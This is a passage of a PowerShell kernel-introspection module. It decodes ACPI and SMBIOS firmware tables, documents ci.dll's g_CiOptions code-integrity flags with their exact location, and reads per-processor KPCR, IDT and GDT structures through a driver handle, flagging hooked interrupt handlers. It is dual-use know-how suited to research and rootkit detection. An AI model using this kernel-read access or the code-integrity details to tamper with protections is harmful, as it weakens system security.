                                $decoded['SMI Command']    = '0x{0:X}' -f $f.SMI_CMD
                                $decoded['ACPI Enable']    = '0x{0:X2}' -f $f.ACPI_ENABLE
                                $decoded['ACPI Disable']   = '0x{0:X2}' -f $f.ACPI_DISABLE
                                $decoded['PM Timer Length'] = $f.PM_TMR_LEN

                                $flags = $f.Flags
                                $flagNames = @()
                                if ($flags -band 0x0001)   { $flagNames += 'WBINVD' }
                                if ($flags -band 0x0002)   { $flagNames += 'WBINVD_FLUSH' }
                                if ($flags -band 0x0004)   { $flagNames += 'PROC_C1' }
                                if ($flags -band 0x0008)   { $flagNames += 'P_LVL2_UP' }
                                if ($flags -band 0x0010)   { $flagNames += 'PWR_BUTTON' }
                                if ($flags -band 0x0020)   { $flagNames += 'SLP_BUTTON' }
                                if ($flags -band 0x0040)   { $flagNames += 'FIX_RTC' }
                                if ($flags -band 0x0080)   { $flagNames += 'RTC_S4' }
                                if ($flags -band 0x0100)   { $flagNames += 'TMR_VAL_EXT' }
                                if ($flags -band 0x0200)   { $flagNames += 'DCK_CAP' }
                                if ($flags -band 0x0400)   { $flagNames += 'RESET_REG_SUP' }
                                if ($flags -band 0x0800)   { $flagNames += 'SEALED_CASE' }
                                if ($flags -band 0x1000)   { $flagNames += 'HEADLESS' }
                                if ($flags -band 0x2000)   { $flagNames += 'CPU_SW_SLP' }
                                if ($flags -band 0x4000)   { $flagNames += 'PCI_EXP_WAK' }
                                if ($flags -band 0x8000)   { $flagNames += 'USE_PLATFORM_CLOCK' }
                                if ($flags -band 0x10000)  { $flagNames += 'S4_RTC_STS_VALID' }
                                if ($flags -band 0x20000)  { $flagNames += 'REMOTE_POWER_ON' }
                                if ($flags -band 0x40000)  { $flagNames += 'APIC_CLUSTER' }
                                if ($flags -band 0x80000)  { $flagNames += 'APIC_PHYSICAL' }
                                if ($flags -band 0x100000) { $flagNames += 'HW_REDUCED_ACPI' }
                                if ($flags -band 0x200000) { $flagNames += 'LOW_POWER_S0' }
                                $decoded['Flags'] = '0x{0:X} ({1})' -f $flags, ($flagNames -join ', ')

                                if ($tBytes.Length -ge 148 -and $f.X_DSDT -ne 0) {
                                    $decoded['X_DSDT'] = '0x{0:X}' -f ([UInt64]$f.X_DSDT)
                                }
                            }
                        }
                        'APIC' {
                            if ($tBytes.Length -ge 44) {
                                $m = [Fw]::Read($tBytes, 0, [Madt])
                                $decoded['Local APIC Addr'] = '0x{0:X}' -f $m.LocalApicAddr
                                $decoded['Flags'] = if ($m.Flags -band 1) { 'PCAT_COMPAT (dual 8259)' } else { 'No PCAT_COMPAT' }

                                $lapics = 0; $ioapics = 0; $x2apics = 0; $overrides = 0
                                $p = 44
                                while ($p + 2 -le $tBytes.Length) {
                                    $eType = $tBytes[$p]; $eLen = $tBytes[$p + 1]
                                    if ($eLen -lt 2) { break }
                                    switch ($eType) {
                                        0  { $lapics++ }
                                        1  { $ioapics++ }
                                        2  { $overrides++ }
                                        9  { $x2apics++ }
                                    }
                                    $p += $eLen
                                }
                                $decoded['Local APICs']     = $lapics
                                $decoded['I/O APICs']       = $ioapics
                                $decoded['x2APICs']         = $x2apics
                                $decoded['Int Overrides']   = $overrides
                            }
                        }
                        'MCFG' {
                            if ($tBytes.Length -ge 60) {
                                $p = 44; $segIdx = 0
                                while ($p + 16 -le $tBytes.Length) {
                                    $seg = [Fw]::Read($tBytes, $p, [McfgSeg])
                                    $decoded["Segment $segIdx"] = 'PCI {0}: base 0x{1:X}, bus {2:X2}-{3:X2}' -f $seg.PciSegment, ([UInt64]$seg.BaseAddress), $seg.StartBus, $seg.EndBus
                                    $p += 16; $segIdx++
                                }
                            }
                        }
                        'HPET' {
                            if ($tBytes.Length -ge 56) {
                                $h = [Fw]::Read($tBytes, 0, [Hpet])
                                $decoded['Event Timer Block ID'] = '0x{0:X8}' -f $h.EventTimerBlockId
                                $decoded['Base Address']         = '0x{0:X}' -f ([UInt64]$h.BaseAddress)
                                $decoded['HPET Number']          = $h.HpetNumber
                                $decoded['Min Clock Tick']       = $h.MinClockTick
                            }
                        }
                        'DMAR' {
                            if ($tBytes.Length -ge 48) {
                                $d = [Fw]::Read($tBytes, 0, [Dmar])
                                $decoded['Host Address Width'] = "$($d.HostAddrWidth) bits (max phys addr bit {0})" -f ($d.HostAddrWidth + 1)
                                $flagList = @()
                                if ($d.Flags -band 0x01) { $flagList += 'INTR_REMAP' }
                                if ($d.Flags -band 0x02) { $flagList += 'X2APIC_OPT_OUT' }
                                if ($d.Flags -band 0x04) { $flagList += 'DMA_CTRL_PLATFORM_OPT_IN' }
                                $decoded['Flags'] = '0x{0:X2} ({1})' -f $d.Flags, ($(if ($flagList) { $flagList -join ', ' } else { 'none' }))

                                $p = 48
                                $dmarUnits = @{}
                                while ($p + 4 -le $tBytes.Length) {
                                    $rType = [BitConverter]::ToUInt16($tBytes, $p)
                                    $rLen  = [BitConverter]::ToUInt16($tBytes, $p + 2)
                                    if ($rLen -lt 4) { break }
                                    $rName = switch ($rType) {
                                        0 { 'DRHD' }; 1 { 'RMRR' }; 2 { 'ATSR' }
                                        3 { 'RHSA' }; 4 { 'ANDD' }; 5 { 'SATC' }
                                        default { "Type$rType" }
                                    }
                                    if ($dmarUnits.ContainsKey($rName)) { $dmarUnits[$rName]++ }
                                    else { $dmarUnits[$rName] = 1 }
                                    $p += $rLen
                                }
                                foreach ($k in $dmarUnits.Keys) { $decoded[$k] = $dmarUnits[$k] }
                            }
                        }
                        'TPM2' {
                            if ($tBytes.Length -ge 52) {
                                $t2 = [Fw]::Read($tBytes, 0, [Tpm2])
                                $smNames = @{
                                    0='Not Allowed'; 2='ACPI Start'; 6='Memory Mapped I/O'
                                    7='Command Response Buffer'; 8='Command Response Buffer (ACPI Start)'
                                    11='CRB with ACPI Start'; 12='CRB'
                                }
                                $decoded['Platform Class']   = $t2.PlatformClass
                                $decoded['Control Area']     = '0x{0:X}' -f ([UInt64]$t2.ControlArea)
                                $decoded['Start Method']     = if ($smNames.ContainsKey([int]$t2.StartMethod)) { $smNames[[int]$t2.StartMethod] } else { "0x{0:X}" -f $t2.StartMethod }
                            }
                        }
                        'WPBT' {
                            if ($tBytes.Length -ge 52) {
                                $w = [Fw]::Read($tBytes, 0, [Wpbt])
                                $decoded['Binary Size']    = '{0:N0} bytes (0x{0:X})' -f $w.BinarySize
                                $decoded['Binary PA']      = '0x{0:X}' -f ([UInt64]$w.BinaryPA)
                                $decoded['Content Type']   = if ($w.ContentType -eq 1) { 'PE' } else { "0x{0:X2}" -f $w.ContentType }
                            }
                        }
                        'BGRT' {
                            if ($tBytes.Length -ge 56) {
                                $bg = [Fw]::Read($tBytes, 0, [Bgrt])
                                $decoded['Version']     = $bg.Version
                                $decoded['Status']      = if ($bg.Status -band 1) { 'Displayed' } else { 'Not Displayed' }
                                $decoded['Image Type']  = if ($bg.ImageType -eq 0) { 'BMP' } else { "0x{0:X2}" -f $bg.ImageType }
                                $decoded['Image PA']    = '0x{0:X}' -f ([UInt64]$bg.ImageAddress)
                                $decoded['Offset (X,Y)'] = "$($bg.ImageOffsetX), $($bg.ImageOffsetY)"
                            }
                        }
                        'WSMT' {
                            if ($tBytes.Length -ge 40) {
                                $ws = [Fw]::Read($tBytes, 0, [Wsmt])
                                $wfl = @()
                                if ($ws.ProtectionFlags -band 1) { $wfl += 'FIXED_COMM_BUFFERS' }
                                if ($ws.ProtectionFlags -band 2) { $wfl += 'COMM_BUFFER_NESTED_PTR_FLUSH' }
                                if ($ws.ProtectionFlags -band 4) { $wfl += 'SYSTEM_RESOURCE_PROTECTION' }
                                $decoded['Protection Flags'] = '0x{0:X} ({1})' -f $ws.ProtectionFlags, ($(if ($wfl) { $wfl -join ', ' } else { 'none' }))
                            }
                        }
                        'LPIT' {
                            if ($tBytes.Length -gt 44) {
                                $p = 44; $lpitIdx = 0
                                while ($p + 4 -le $tBytes.Length) {
                                    $lpType = [BitConverter]::ToUInt32($tBytes, $p)
                                    $lpLen  = [BitConverter]::ToUInt32($tBytes, $p + 4)
                                    if ($lpLen -lt 8) { break }
                                    $decoded["LPI State $lpitIdx"] = 'Type {0}, Length {1}' -f $lpType, $lpLen
                                    $p += [int]$lpLen; $lpitIdx++
                                }
                            }
                        }
                    }

                    $acpiTables.Add([PSCustomObject]@{
                        Signature  = $sig
                        Length     = $tLen
                        OemId      = $oemId
                        OemTableId = $oemTbl
                        OemRev     = $oemRev
                        CreatorId  = $creatorId
                        CreatorRev = $creatorRev
                        PA         = '0x{0:X}' -f ([UInt64]$entryPA)
                        RawPA      = $entryPA
                        Decoded    = $decoded
                        Bytes      = $tBytes
                    })
                }
            }
        }
    }

    [PSCustomObject]@{
        SmbiosVersion = $epVersion
        SmbiosPA      = '0x{0:X}' -f ([UInt64]$smbiosPA)
        SmbiosSize    = $smbiosLen
        SmbiosRecords = $smbiosRecords
        AcpiRevision  = $acpiRev
        AcpiRoot      = $rootInfo
        AcpiTables    = $acpiTables
    }
}
function Format-FirmwareTables {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle
    )
    $dump = Dump-FirmwareTables -Handle $Handle

    # -- SMBIOS summary --
    Write-Host
    Write-Host "================================================================" -ForegroundColor Cyan
    Write-Host "  SMBIOS / ACPI Firmware Dump" -ForegroundColor Cyan
    Write-Host "================================================================" -ForegroundColor Cyan
    ""
    "  $($dump.SmbiosVersion)"
    "  Table @ $($dump.SmbiosPA) ($($dump.SmbiosSize) bytes)"
    ""

    # print decoded fields for important types, everything else as compact rows
    $decodedTypes = @(0, 1, 2, 3, 4, 7, 16, 17, 43)

    foreach ($rec in $dump.SmbiosRecords) {
        if ($rec.Type -eq 127) { continue }

        $hasFields = $rec.Fields -and $rec.Fields.Count -gt 0
        $isDecoded = $rec.Type -in $decodedTypes -and $hasFields

        if ($isDecoded) {
            Write-Host ("--- [$($rec.Type)] $($rec.Name) (Handle $($rec.Handle)) ---") -ForegroundColor Yellow
            foreach ($k in $rec.Fields.Keys) {
                $v = $rec.Fields[$k]
                if ($v -ne $null -and "$v".Trim() -ne '') {
                    "  {0,-22} {1}" -f "${k}:", $v
                }
            }
            ""
        }
    }

    # compact table of all records
    Write-Host "--- All SMBIOS Structures ---" -ForegroundColor DarkGray
    $dump.SmbiosRecords | Format-Table @(
        @{L='#';   E={$_.Index}; W=3}
        @{L='Type'; E={$_.Type};  W=4}
        @{L='Name'; E={$_.Name};  W=38}
        @{L='Hndl'; E={$_.Handle}; W=8}
    ) -AutoSize

    # -- ACPI summary --
    ""
    Write-Host "================================================================" -ForegroundColor Cyan
    Write-Host "  ACPI Tables" -ForegroundColor Cyan
    Write-Host "================================================================" -ForegroundColor Cyan
    ""
    "  $($dump.AcpiRoot)"
    ""

    $dump.AcpiTables | Format-Table @(
        @{L='Sig';    E={$_.Signature}; W=5}
        @{L='OemId';  E={$_.OemId};     W=8}
        @{L='OemTable'; E={$_.OemTableId}; W=12}
        @{L='Rev';    E={$_.OemRev};    W=6}
        @{L='Creator'; E={$_.CreatorId}; W=5}
        @{L='Length'; E={$_.Length};     W=7}
        @{L='PA';     E={$_.PA};        W=14}
    ) -AutoSize

    # decoded fields per ACPI table
    foreach ($t in $dump.AcpiTables) {
        if ($t.Decoded -and $t.Decoded.Count -gt 0) {
            Write-Host ("--- $($t.Signature) ($($t.PA)) ---") -ForegroundColor Yellow
            foreach ($k in $t.Decoded.Keys) {
                "  {0,-24} {1}" -f "${k}:", $t.Decoded[$k]
            }
            ""
        }
    }

    <#
    # hex dumps - fast inline formatter (no Format-Hex pipeline overhead)
    $hasHexView = [bool](Get-Command Format-HexView -ErrorAction SilentlyContinue)

    foreach ($t in $dump.AcpiTables) {
        $bytes = $t.Bytes
        if (-not $bytes -or $bytes.Length -eq 0) { continue }

        ""
        Write-Host ("=== {0} | OemId: {1} | PA: {2} | TableLen: {3} | Dumped: {4} ===" -f $t.Signature, $t.OemId, $t.PA, $t.Length, $bytes.Length) -ForegroundColor DarkGray

        if ($hasHexView) {
            $ptr = [Marshal]::AllocHGlobal($bytes.Length)
            try {
                [Marshal]::Copy($bytes, 0, $ptr, $bytes.Length)
                Format-HexView -Address $ptr -Size $bytes.Length -Mode 16x
            }
            finally {
                [Marshal]::FreeHGlobal($ptr)
            }
        }
        else {
            # fast hex dump - builds entire output as one string
            $rows = [int][Math]::Ceiling($bytes.Length / 16)
            "--- Total: $($bytes.Length) bytes | Alignment: 16x ---"
            $sb = [System.Text.StringBuilder]::new($rows * 60)
            for ($r = 0; $r -lt $rows; $r++) {
                $o = $r * 16
                [void]$sb.Append(('{0:X4} : ' -f $o))
                $end = [Math]::Min($o + 16, $bytes.Length)
                for ($b = $o; $b -lt $end; $b++) {
                    [void]$sb.Append(('{0:X2} ' -f $bytes[$b]))
                }
                [void]$sb.AppendLine()
            }
            $sb.ToString()
        }
    }
    #>
}
#endregion
#region CI

# g_CiOptions Code Integrity runtime flags (ci.dll)
#
# Verified against ci.dll + ci.pdb
#   PDB GUID : {79518881-5227-1837-BC75-2406FC8168D6}
#   g_CiOptions RVA : 0x3A238  (.data section)
#   Initial value   : 0x19929  (bits 0,3,5,8,11,12,15,16)
#
# Sources: CiInitialize (.text), CipUpdateCodeIntegrityOptions (PAGE),
#          HVCI query path (PAGE @ 0x5D523), WDAC trust path (PAGE @ 0x63C70)

[Flags()]
enum CodeIntegrityOptions {
    None                    = 0x0000
    CiDebugFlag0            = 0x0001      # Registry: DebugFlags bit 0. In default value.
    Enabled                 = 0x0002      # CI enforcement active. TEST cl,2 on g_CiOptions.
    CiPolicyActive          = 0x0004      # CiInitialize: OR ecx,6 set with Enabled when SI policy enforcement active. CiValidateImageHeader: controls reprieve strictness.
    TestSign                = 0x0008      # BCD TESTSIGNING option. In default value.
    AllowDebugWithEnabled   = 0x0010      # Registry: DebugFlags bit 4.
    FlightSign              = 0x0020      # SI policy: allow flight-signed code. In default value.
    UmciAuditMode           = 0x0040      # Registry: UMCIAuditMode = 1. Written to g_CiOptions @ 0x46741.
    UmciNoDebugBreak        = 0x0080      # Registry: UMCINoDebugBreak = 1. Written to g_CiOptions @ 0x46750.
    UmciEnabled             = 0x0100      # SI policy: User-Mode CI enabled. In default value. BTS @ 0x369B.
    SiPolicyOption2         = 0x0200      # SI policy flags bit 2. BTS ecx,9 in CipUpdate.
    CiDebugFlag10           = 0x0400      # Registry: DebugFlags bit 10. TEST @ 0x56909.
    SiPolicyOption4         = 0x0800      # In default value (0x19929). Purpose undetermined.
    SiPolicyOption6         = 0x1000      # SI policy flags bit 6. In default value. BTS @ 0x3751.
                                          # bit 13 (0x2000) - not in g_CiOptions; HVCI output struct only
    HvciIumEnabled          = 0x4000      # VTL1 HVCI option 0x04 Isolated User Mode. BTS @ 0x45690. 6 TEST refs.
    HvciKmciEnabled         = 0x8000      # VTL1 HVCI option 0x02 Kernel-Mode CI. In default value. BTS @ 0x45542.
    HvciKmciStrictMode      = 0x10000     # VTL1 HVCI option 0x20 Strict mode. In default value. BTS @ 0x45683.
    HvciStrictSuffix        = 0x20000     # BT on g_CiOptions @ 0x5D544 sets HVCI query output bit 31.
    HvciOption40000         = 0x40000     # BT on g_CiOptions @ 0x5D52C sets HVCI query output bit 0.
    HvciOption80000         = 0x80000     # BT on g_CiOptions @ 0x5D538 sets HVCI query output bit 1.
                                          # bit 20 (0x100000) not observed
    HvciDisableAllowed      = 0x200000    # VTL1 HVCI option 0x40 allows disabling HVCI. BTS @ 0x4569D.
                                          # bit 22 (0x400000) not observed
    TestCertTrustedByPolicy = 0x800000    # WDAC policy trusts test code-signing CA. BTS directly @ 0x63C70.
    TestSignTrustedByPolicy = 0x1000000   # WDAC policy trusts TestSign EKU. Not confirmed in this build.
}
#endregion
#region CPU
function Get-KpcrInfo {
    <#
    .SYNOPSIS
        Reads per-processor KPCR / KPRCB structures via MSR 0xC0000101 (IA32_GS_BASE).
    .DESCRIPTION
        For each logical processor (or a specific one), reads MSR IA32_GS_BASE to obtain
        the KPCR virtual address, then bulk-reads the KPCR header and embedded KPRCB fields.
        Optionally parses IDT entries (256 x KIDTENTRY64), GDT entries, and TSS (KTSS64).
        Flags hooked IDT ISRs by resolving each address against loaded kernel modules.
    .PARAMETER Handle
        Driver handle from Get-DriverHandle.
    .PARAMETER ProcessorIndex
        Zero-based processor index. Default: all processors.
    .PARAMETER IncludeIDT
        Parse and return IDT entries (256 interrupt gates). Flags ISRs outside ntoskrnl.
    .PARAMETER IncludeGDT
        Parse and return GDT entries with correct 8/16-byte stride handling.
    .PARAMETER IncludeTSS
        Parse and return TSS64 (RSP0-2, IST1-7, IoMapBase) from TssBase.
    .EXAMPLE
        Get-KpcrInfo -Handle $h | Format-List
    .EXAMPLE
        Get-KpcrInfo -Handle $h -ProcessorIndex 0 -IncludeIDT | Select-Object -ExpandProperty IDT | Where-Object Hooked
    .EXAMPLE
        $r = Get-KpcrInfo -Handle $h -ProcessorIndex 0 -IncludeGDT -IncludeTSS
        $r.GDT | Format-Table -AutoSize
        $r.TSS | Format-List
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [Parameter()]
        [Int32]$ProcessorIndex = -1,

        [switch]$IncludeIDT,
        [switch]$IncludeGDT,
        [switch]$IncludeTSS
    )

    Assert-KernelHandle $Handle

    # -- Processor count -----------------------------------------------
    $cpuCount = [Environment]::ProcessorCount
    if ($ProcessorIndex -ge $cpuCount) {
        Write-Error "ProcessorIndex $ProcessorIndex exceeds processor count ($cpuCount)"
        return
    }

    $cores = if ($ProcessorIndex -ge 0) { @($ProcessorIndex) } else { 0..($cpuCount - 1) }
    $results = @()

    foreach ($core in $cores) {
        # -- Step 1: Read MSR IA32_GS_BASE (0xC0000101) ----------------
        $msr = Read-CpuMsr -Handle $Handle -MsrIndex 0xC0000101 -CoreIndex $core
        if (-not $msr -or $msr.Value -eq 0) {
            Write-Warning "Core $core : Failed to read IA32_GS_BASE"
            continue
        }
        $kpcrVA = $msr.Value

        # -- Step 2: Bulk read KPCR header (0x180 bytes) ---------------
        $kpcrBytes = Read-KernelSafe -Handle $Handle -VA $kpcrVA -Size 0x180
        if (-not $kpcrBytes) {
            Write-Warning "Core $core : Failed to read KPCR at 0x$($kpcrVA.ToString('X16'))"
            continue
        }

        # Parse KPCR fields
        $gdtBase     = [BitConverter]::ToInt64($kpcrBytes, 0x00)
        $tssBase     = [BitConverter]::ToInt64($kpcrBytes, 0x08)
        $userRsp     = [BitConverter]::ToUInt64($kpcrBytes, 0x10)
        $selfPtr     = [BitConverter]::ToInt64($kpcrBytes, 0x18)
        $prcbPtr     = [BitConverter]::ToInt64($kpcrBytes, 0x20)
        $idtBase     = [BitConverter]::ToInt64($kpcrBytes, 0x38)
        $irql        = $kpcrBytes[0x50]
        $obsoleteNum = $kpcrBytes[0x52]
        $majorVer    = [BitConverter]::ToUInt16($kpcrBytes, 0x60)
        $minorVer    = [BitConverter]::ToUInt16($kpcrBytes, 0x62)
        $stallScale  = [BitConverter]::ToUInt32($kpcrBytes, 0x64)
        $l2CacheSize = [BitConverter]::ToUInt32($kpcrBytes, 0xBC)
        $kdVerBlock  = [BitConverter]::ToInt64($kpcrBytes, 0x108)

        # SelfPtr validation
        $selfValid = ($selfPtr -eq $kpcrVA)

        # -- Step 3: Bulk read KPRCB (at KPCR+0x180) ------------------
        $prcbReadSize = 0x85A8
        $prcbBytes = Read-KernelSafe -Handle $Handle -VA ($kpcrVA + 0x180) -Size $prcbReadSize
        if (-not $prcbBytes -or $prcbBytes.Length -lt 0xD4) {
            Write-Warning "Core $core : Failed to read KPRCB at 0x$(($kpcrVA + 0x180).ToString('X16'))"
            continue
        }

        # Parse KPRCB fields
        $mxCsr          = [BitConverter]::ToUInt32($prcbBytes, 0x00)
        $interruptReq   = $prcbBytes[0x06]
        $currentThread  = [BitConverter]::ToInt64($prcbBytes, 0x08)
        $nextThread     = [BitConverter]::ToInt64($prcbBytes, 0x10)
        $idleThread     = [BitConverter]::ToInt64($prcbBytes, 0x18)
        $nestingLevel   = $prcbBytes[0x20]
        $procNumber     = [BitConverter]::ToUInt32($prcbBytes, 0x24)
        $rspBase        = [BitConverter]::ToUInt64($prcbBytes, 0x28)
        $cpuType        = [int]$prcbBytes[0x40]
        $cpuId          = [int]$prcbBytes[0x41]
        $cpuStep        = [BitConverter]::ToUInt16($prcbBytes, 0x42)
        $cpuStepping    = $prcbBytes[0x42]
        $cpuModel       = $prcbBytes[0x43]
        $mhz            = [BitConverter]::ToUInt32($prcbBytes, 0x44)
        $prcbMinorVer   = [BitConverter]::ToUInt16($prcbBytes, 0x88)
        $prcbMajorVer   = [BitConverter]::ToUInt16($prcbBytes, 0x8A)
        $buildType      = $prcbBytes[0x8C]
        $cpuVendor      = $prcbBytes[0x8D]
        $tscFrequency   = [BitConverter]::ToUInt64($prcbBytes, 0x90)
        $coresPerPhys   = [BitConverter]::ToUInt32($prcbBytes, 0x98)
        $logicalPerCore = [BitConverter]::ToUInt32($prcbBytes, 0x9C)
        $parentNode     = [BitConverter]::ToInt64($prcbBytes, 0xC0)
        $groupSetMember = [BitConverter]::ToUInt64($prcbBytes, 0xC8)
        $group          = $prcbBytes[0xD0]
        $initialApicId  = [BitConverter]::ToUInt32($prcbBytes, 0xD4)

        # Vendor string (13 bytes at KPRCB+0x8590)
        $vendorStr = ''
        if ($prcbBytes.Length -ge (0x8590 + 13)) {
            $vendorStr = [System.Text.Encoding]::ASCII.GetString($prcbBytes, 0x8590, 13).TrimEnd([char]0)
        }

        # Timing counters
        $keSystemCalls     = 0
        $keContextSwitches = 0
        $interruptCount    = 0
        $kernelTime        = 0
        $userTime          = 0
        $dpcTime           = 0
        $interruptTime     = 0
        if ($prcbBytes.Length -ge 0x7E94) {
            $keSystemCalls     = [BitConverter]::ToUInt32($prcbBytes, 0x2D38)
            $keContextSwitches = [BitConverter]::ToUInt32($prcbBytes, 0x2D3C)
            $interruptCount    = [BitConverter]::ToUInt32($prcbBytes, 0x7E80)
            $kernelTime        = [BitConverter]::ToUInt32($prcbBytes, 0x7E84)
            $userTime          = [BitConverter]::ToUInt32($prcbBytes, 0x7E88)
            $dpcTime           = [BitConverter]::ToUInt32($prcbBytes, 0x7E8C)
            $interruptTime     = [BitConverter]::ToUInt32($prcbBytes, 0x7E90)
        }

        # FeatureBits (8 bytes at KPRCB+0x85A0)
        $featureBits = [UInt64]0
        if ($prcbBytes.Length -ge (0x85A0 + 8)) {
            $featureBits = [BitConverter]::ToUInt64($prcbBytes, 0x85A0)
        } else {
            $fbBytes = Read-KernelSafe -Handle $Handle -VA ($kpcrVA + 0x180 + 0x85A0) -Size 8
            if ($fbBytes) { $featureBits = [BitConverter]::ToUInt64($fbBytes, 0) }
        }

        # Resolve CurrentThread -> module name
        $currentThreadModule = ''
        if ($currentThread -ne 0) {
            try {
                $mod = Resolve-VaToModule -Handle $Handle -VA $currentThread
                if ($mod) { $currentThreadModule = $mod.Module }
            } catch {}
        }

        # CpuVendor enum
        $cpuVendorName = switch ($cpuVendor) {
            0 { 'Unknown' }
            1 { 'AMD' }
            2 { 'Intel' }
            3 { 'Cyrix' }
            default { "Vendor_$cpuVendor" }
        }

        # BuildType
        $buildTypeName = switch ($buildType) {
            0 { 'Free (Release)' }
            1 { 'Checked (Debug)' }
            default { "Type_$buildType" }
        }

        # -- Build result object ---------------------------------------
        $info = [PSCustomObject]@{
            # -- KPCR header --
            Processor        = $core
            KpcrAddress      = '0x' + $kpcrVA.ToString('X16')
            SelfPtr          = '0x' + $selfPtr.ToString('X16')
            SelfPtrValid     = $selfValid
            GdtBase          = '0x' + $gdtBase.ToString('X16')
            IdtBase          = '0x' + $idtBase.ToString('X16')
            TssBase          = '0x' + $tssBase.ToString('X16')
            Irql             = $irql
            MajorVersion     = $majorVer
            MinorVersion     = $minorVer
            StallScaleFactor = $stallScale
            L2CacheSize      = $l2CacheSize
            KdVersionBlock   = '0x' + $kdVerBlock.ToString('X16')

            # -- KPRCB core --
            PrcbAddress      = '0x' + ($kpcrVA + 0x180).ToString('X16')
            CurrentPrcbPtr   = '0x' + $prcbPtr.ToString('X16')
            ProcNumber       = $procNumber
            CurrentThread    = '0x' + $currentThread.ToString('X16')
            NextThread       = '0x' + $nextThread.ToString('X16')
            IdleThread       = '0x' + $idleThread.ToString('X16')
            NestingLevel     = $nestingLevel
            InterruptRequest = $interruptReq
            RspBase          = '0x' + $rspBase.ToString('X16')
            MxCsr            = '0x' + $mxCsr.ToString('X8')

            # -- CPU info --
            CpuVendor        = $cpuVendorName
            VendorString     = $vendorStr
            CpuType          = $cpuType
            CpuID            = $cpuId
            CpuStep          = '0x' + $cpuStep.ToString('X4')
            CpuModel         = $cpuModel
            CpuStepping      = $cpuStepping
            MHz              = $mhz
            TscFrequency     = $tscFrequency
            CoresPerPhysical = $coresPerPhys
            LogicalPerCore   = $logicalPerCore
            InitialApicId    = $initialApicId
            FeatureBits      = '0x' + $featureBits.ToString('X16')

            # -- Topology --
            Group            = $group
            GroupSetMember    = '0x' + $groupSetMember.ToString('X16')
            ParentNode       = '0x' + $parentNode.ToString('X16')

            # -- Version --
            PrcbMajorVersion = $prcbMajorVer
            PrcbMinorVersion = $prcbMinorVer
            BuildType        = $buildTypeName

            # -- Counters --
            KeSystemCalls     = $keSystemCalls
            KeContextSwitches = $keContextSwitches
            InterruptCount    = $interruptCount
            KernelTime        = $kernelTime
            UserTime          = $userTime
            DpcTime           = $dpcTime
            InterruptTime     = $interruptTime
        }

        if (-not $selfValid) {
            Write-Warning "Core $core : SelfPtr mismatch! KPCR.Self=0x$($selfPtr.ToString('X16')) != KpcrVA=0x$($kpcrVA.ToString('X16'))"
        }

        # -- Step 4: Parse IDT (optional) ------------------------------
        if ($IncludeIDT -and $idtBase -ne 0) {
            $idtSize  = 256 * 0x10  # 256 entries x 16 bytes = 4096
            $idtBytes = Read-KernelSafe -Handle $Handle -VA $idtBase -Size $idtSize
            if ($idtBytes -and $idtBytes.Length -eq $idtSize) {
                $idtEntries = @()
                for ($i = 0; $i -lt 256; $i++) {
                    $off = $i * 0x10

                    $offsetLow    = [BitConverter]::ToUInt16($idtBytes, $off + 0x00)
                    $selector     = [BitConverter]::ToUInt16($idtBytes, $off + 0x02)
                    $attrWord     = [BitConverter]::ToUInt16($idtBytes, $off + 0x04)
                    $offsetMiddle = [BitConverter]::ToUInt16($idtBytes, $off + 0x06)
                    $offsetHigh   = [BitConverter]::ToUInt32($idtBytes, $off + 0x08)

                    $istIndex = $attrWord -band 0x7
                    $gateType = ($attrWord -shr 8) -band 0x1F
                    $dpl      = ($attrWord -shr 13) -band 0x3
                    $present  = ($attrWord -shr 15) -band 0x1

                    # Reconstruct full 64-bit ISR address
                    [UInt64]$isrAddr = ([UInt64]$offsetHigh -shl 32) -bor ([UInt64]$offsetMiddle -shl 16) -bor [UInt64]$offsetLow
                    # Canonical sign-extension (bit 47 set -> fill bits 48-63)
                    if ($offsetHigh -band 0x80000000) {
                        $isrAddr = $isrAddr -bor 0xFFFF000000000000L
                    }

                    $gateTypeName = switch ($gateType) {
                        0x05 { 'TaskGate' }
                        0x0E { 'IntGate' }
                        0x0F { 'TrapGate' }
                        default { "Type_0x$($gateType.ToString('X2'))" }
                    }

                    $isrModule = ''
                    $hooked = $false
                    if ($present -and $isrAddr -ne 0) {
                        try {
                            $mod = Resolve-VaToModule -Handle $Handle -VA ([Int64]$isrAddr)
                            if ($mod) {
                                $isrModule = $mod.Module
                                if ($isrModule -and $isrModule -notmatch '^ntoskrnl') {
                                    $hooked = $true
                                }
                            }
                        } catch {}
                    }

                    $idtEntries += [PSCustomObject]@{
                        Vector    = $i
                        VectorHex = '0x' + $i.ToString('X2')
                        ISR       = '0x' + $isrAddr.ToString('X16')
                        Selector  = '0x' + $selector.ToString('X4')
                        GateType  = $gateTypeName
                        DPL       = $dpl
                        Present   = [bool]$present
                        IST       = $istIndex
                        Module    = $isrModule
                        Hooked    = $hooked
                    }
                }
                $info | Add-Member -NotePropertyName 'IDT' -NotePropertyValue $idtEntries
                $info | Add-Member -NotePropertyName 'HookedIDTCount' -NotePropertyValue @($idtEntries | Where-Object Hooked).Count
            } else {
                Write-Warning "Core $core : Failed to read IDT at 0x$($idtBase.ToString('X16'))"
            }
        }

        # -- Step 5: Parse GDT (optional) - fixed 8-byte stride --------
        if ($IncludeGDT -and $gdtBase -ne 0) {
            # Read raw GDT bytes; typical Windows x64 GDT is ~0x70 bytes
            # Read 0x100 (256) bytes to cover any extended GDT
            $gdtReadSize = 0x100
            $gdtBytes = Read-KernelSafe -Handle $Handle -VA $gdtBase -Size $gdtReadSize
            if ($gdtBytes) {
                $gdtEntries = @()
                $off = 0
                while ($off + 8 -le $gdtBytes.Length) {
                    $selector = $off  # Selector = byte offset from GDT base

                    # Read lower 8 bytes of the descriptor
                    $dwordLo = [BitConverter]::ToUInt32($gdtBytes, $off)
                    $dwordHi = [BitConverter]::ToUInt32($gdtBytes, $off + 4)

                    # Skip null entries (advance by 8)
                    if ($dwordLo -eq 0 -and $dwordHi -eq 0) {
                        $off += 8
                        continue
                    }

                    # Parse standard 8-byte descriptor fields
                    # Bytes 0-1: Limit[15:0]       Bytes 2-3: Base[15:0]
                    # Byte 4: Base[23:16]          Byte 5: Access (Type|S|DPL|P)
                    # Byte 6: Limit[19:16] | Flags Byte 7: Base[31:24]
                    $limitLow   = $dwordLo -band 0xFFFF
                    $baseLow    = ($dwordLo -shr 16) -band 0xFFFF
                    $baseMid    = $dwordHi -band 0xFF
                    $accessByte = ($dwordHi -shr 8) -band 0xFF
                    $limitHi4   = ($dwordHi -shr 16) -band 0x0F
                    $flagsHi    = ($dwordHi -shr 20) -band 0x0F
